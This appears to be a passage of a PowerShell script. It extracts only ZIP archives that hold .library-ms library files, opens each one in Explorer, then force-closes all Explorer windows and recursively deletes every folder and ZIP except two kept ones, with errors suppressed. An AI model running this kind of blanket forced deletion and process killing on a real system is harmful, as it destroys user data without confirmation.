$keepFolders = @("KeePass-2.58", "Everything-1.4.1.1026.x64")

# Open the folder in Explorer
Start-Process explorer.exe $folderPath

# Wait a bit to ensure Explorer opens
Start-Sleep -Seconds 2

# Shell COM object for GUI-like operations
$shell = New-Object -ComObject Shell.Application

# Track extracted folders for cleanup (except the ones to keep)
$extractedFolders = @()

# Process each ZIP file
Get-ChildItem -Path $folderPath -Filter *.zip | ForEach-Object {
    $zipFile = $_
    $destination = Join-Path $folderPath $zipFile.BaseName

    # Skip if this ZIP is in the keep list
    if ($keepZips -contains $zipFile.Name) {
        return
    }

    # Inspect contents of the ZIP
    $zipShell = $shell.NameSpace($zipFile.FullName)
    if (-not $zipShell) {
        return
    }

    $hasLibraryMs = $false
    foreach ($item in $zipShell.Items()) {
        if ($item.Type -eq "Library") {
            $hasLibraryMs = $true
            break
        }

    }
    # Skip extraction if no .library-ms file found
    if (-not $hasLibraryMs) {
        return
    }

    # Create destination folder if it doesn't exist
    if (-not (Test-Path $destination)) {
        New-Item -ItemType Directory -Path $destination | Out-Null
    }

    # Extract with GUI progress
    $destShell = $shell.NameSpace($destination)
    $destShell.CopyHere($zipShell.Items(), 0x14)

    # Save folder for later deletion
    $extractedFolders += $destination

    # Small delay before opening folder
    Start-Sleep -Seconds 2
    Start-Process explorer.exe $destination
}

# Also open folders of the kept ZIPs
foreach ($folderName in $keepFolders) {
    $fullPath = Join-Path $folderPath $folderName
    if (Test-Path $fullPath) {
        Start-Process explorer.exe $fullPath
    }
}

# Wait 5 seconds before cleanup
Start-Sleep -Seconds 5

# Close all File Explorer windows
Get-Process explorer -ErrorAction SilentlyContinue | Stop-Process -Force

# Delete all extracted folders except the ones to keep
Get-ChildItem -Path $folderPath -Directory | Where-Object {
    $keepFolders -notcontains $_.Name
} | ForEach-Object {
    Remove-Item -Path $_.FullName -Recurse -Force -ErrorAction SilentlyContinue
}

# Delete all ZIP files except the ones to keep
Get-ChildItem -Path $folderPath -Filter *.zip | Where-Object {
    $keepZips -notcontains $_.Name
} | Remove-Item -Force -ErrorAction SilentlyContinue
```
